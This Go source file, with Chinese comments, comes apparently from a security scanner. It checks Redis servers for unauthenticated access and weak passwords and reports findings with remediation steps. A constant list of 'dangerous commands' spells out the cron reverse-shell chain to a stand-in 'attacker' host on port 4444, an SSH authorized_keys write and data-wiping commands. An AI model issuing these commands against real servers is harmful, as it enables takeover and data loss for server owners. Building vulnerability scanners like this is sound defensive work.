// Package database: redis_check.go Redis 安全检测。
// 通过 RESP 协议检测未授权访问与弱口令。
package database

import (
	"bufio"
	"fmt"
	"net"
	"strings"
	"time"

	"gosm/lib/core"
)

// RedisCheckResult Redis 检测结果
type RedisCheckResult struct {
	Host      string
	Port      int
	Anonymous bool   // 未授权访问
	WeakCred  bool
	Password  string // 成功密码
	Version   string
	Error     string
}

// RedisChecker Redis 检测器
type RedisChecker struct {
	timeout time.Duration
}

// NewRedisChecker 创建检测器
func NewRedisChecker(timeout time.Duration) *RedisChecker {
	if timeout <= 0 {
		timeout = 5 * time.Second
	}
	return &RedisChecker{timeout: timeout}
}

// Check 检测目标 Redis
func (c *RedisChecker) Check(host string, port int, passwords []string) (*RedisCheckResult, error) {
	if port == 0 {
		port = 6379
	}
	result := &RedisCheckResult{Host: host, Port: port}

	// 1. 尝试未授权访问（无密码）
	info, err := c.execCommand(host, port, "", []string{"INFO", "server"})
	if err != nil {
		result.Error = "connect: " + err.Error()
		return result, nil
	}
	if !strings.Contains(info, "NOAUTH") {
		// 未授权访问成功
		result.Anonymous = true
		result.Version = extractRedisVersion(info)
		return result, nil
	}

	// 2. 尝试弱口令
	for _, pwd := range passwords {
		info, err := c.execCommand(host, port, pwd, []string{"INFO", "server"})
		if err != nil {
			continue
		}
		if !strings.Contains(info, "NOAUTH") && !strings.Contains(info, "ERR") {
			result.WeakCred = true
			result.Password = pwd
			result.Version = extractRedisVersion(info)
			return result, nil
		}
	}

	result.Error = "auth required and no weak password found"
	return result, nil
}

// execCommand 执行 Redis 命令
func (c *RedisChecker) execCommand(host string, port int, password string, cmd []string) (string, error) {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), c.timeout)
	if err != nil {
		return "", err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(c.timeout))

	reader := bufio.NewReader(conn)
	if password != "" {
		// 发送 AUTH 命令
		authCmd := buildRESPCommand([]string{"AUTH", password})
		if _, err := conn.Write([]byte(authCmd)); err != nil {
			return "", err
		}
		resp, err := reader.ReadString('\n')
		if err != nil {
			return "", err
		}
		if !strings.HasPrefix(strings.TrimSpace(resp), "+OK") {
			return strings.TrimSpace(resp), nil
		}
	}

	// 发送实际命令
	cmdStr := buildRESPCommand(cmd)
	if _, err := conn.Write([]byte(cmdStr)); err != nil {
		return "", err
	}

	// 读取响应（简化：读到 +OK/-NOAUTH/-ERR 或 *N 行）
	var sb strings.Builder
	for i := 0; i < 100; i++ {
		line, err := reader.ReadString('\n')
		if err != nil {
			break
		}
		sb.WriteString(line)
		// 简化：遇到 -NOAUTH/-ERR 立即返回
		trim := strings.TrimSpace(line)
		if strings.HasPrefix(trim, "-NOAUTH") || strings.HasPrefix(trim, "-ERR") {
			break
		}
		// +OK 表示成功
		if strings.HasPrefix(trim, "+OK") {
			break
		}
		// 简化：读完一次 bulk 数据即停
		if i > 0 && strings.HasPrefix(trim, "$") {
			// 下一行是 bulk data 长度
			sizeLine, err := reader.ReadString('\n')
			if err != nil {
				break
			}
			sb.WriteString(sizeLine)
			size := 0
			fmt.Sscanf(strings.TrimSpace(sizeLine), "$%d", &size)
			if size > 0 {
				data := make([]byte, size+2)
				_, _ = conn.Read(data)
				sb.Write(data)
			}
		}
	}
	return sb.String(), nil
}

// buildRESPCommand 构造 RESP 协议命令
func buildRESPCommand(args []string) string {
	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("*%d\r\n", len(args)))
	for _, arg := range args {
		sb.WriteString(fmt.Sprintf("$%d\r\n%s\r\n", len(arg), arg))
	}
	return sb.String()
}

// extractRedisVersion 从 INFO 响应中提取版本
func extractRedisVersion(info string) string {
	lines := strings.Split(info, "\n")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, "redis_version:") {
			return strings.TrimPrefix(line, "redis_version:")
		}
	}
	return ""
}

// ToVulnerability 转为漏洞
func (r *RedisCheckResult) ToVulnerability() *core.Vulnerability {
	if !r.Anonymous && !r.WeakCred {
		return nil
	}
	severity := "high"
	name := "Redis 弱口令"
	evidence := fmt.Sprintf("password=%s version=%s", r.Password, r.Version)
	if r.Anonymous {
		severity = "critical"
		name = "Redis 未授权访问"
		evidence = fmt.Sprintf("no_password version=%s", r.Version)
	}
	return &core.Vulnerability{
		Name:        name,
		Severity:    severity,
		Category:    "Database",
		Target:      fmt.Sprintf("%s:%d", r.Host, r.Port),
		Evidence:    evidence,
		Description: fmt.Sprintf("Redis 服务 %s:%d %s（版本 %s），可读取/篡改数据，可通过 CONFIG SET 写入 SSH 公钥或计划任务", r.Host, r.Port, name, r.Version),
		Remediation: "配置 requirepass 强密码；bind 127.0.0.1 或内网 IP；禁用 CONFIG 命令；启用 AUTH；升级到最新版本。",
		References:  []string{"https://owasp.org/www-community/vulnerabilities/Password_Management_Hardcoded_Password"},
		Discovered:  time.Now().Unix(),
	}
}

// RedisDangerousCommands Redis 危险命令
var RedisDangerousCommands = []string{
	"CONFIG SET dir /var/spool/cron/",
	"CONFIG SET dbfilename root",
	"SET x '\\n* * * * * /bin/bash -i >& /dev/tcp/attacker/4444 0>&1\\n'",
	"SAVE",
	"CONFIG SET dir /root/.ssh/",
	"CONFIG SET dbfilename authorized_keys",
	"SET x 'ssh-rsa AAAA...'",
	"SAVE",
	"FLUSHALL",
	"FLUSHDB",
	"SHUTDOWN",
}

// CheckWritePermission 检查 Redis 是否可写（未授权场景）
func (c *RedisChecker) CheckWritePermission(host string, port int, password string) bool {
	resp, err := c.execCommand(host, port, password, []string{"CONFIG", "GET", "dir"})
	if err != nil {
		return false
	}
	return strings.Contains(resp, "/")
}
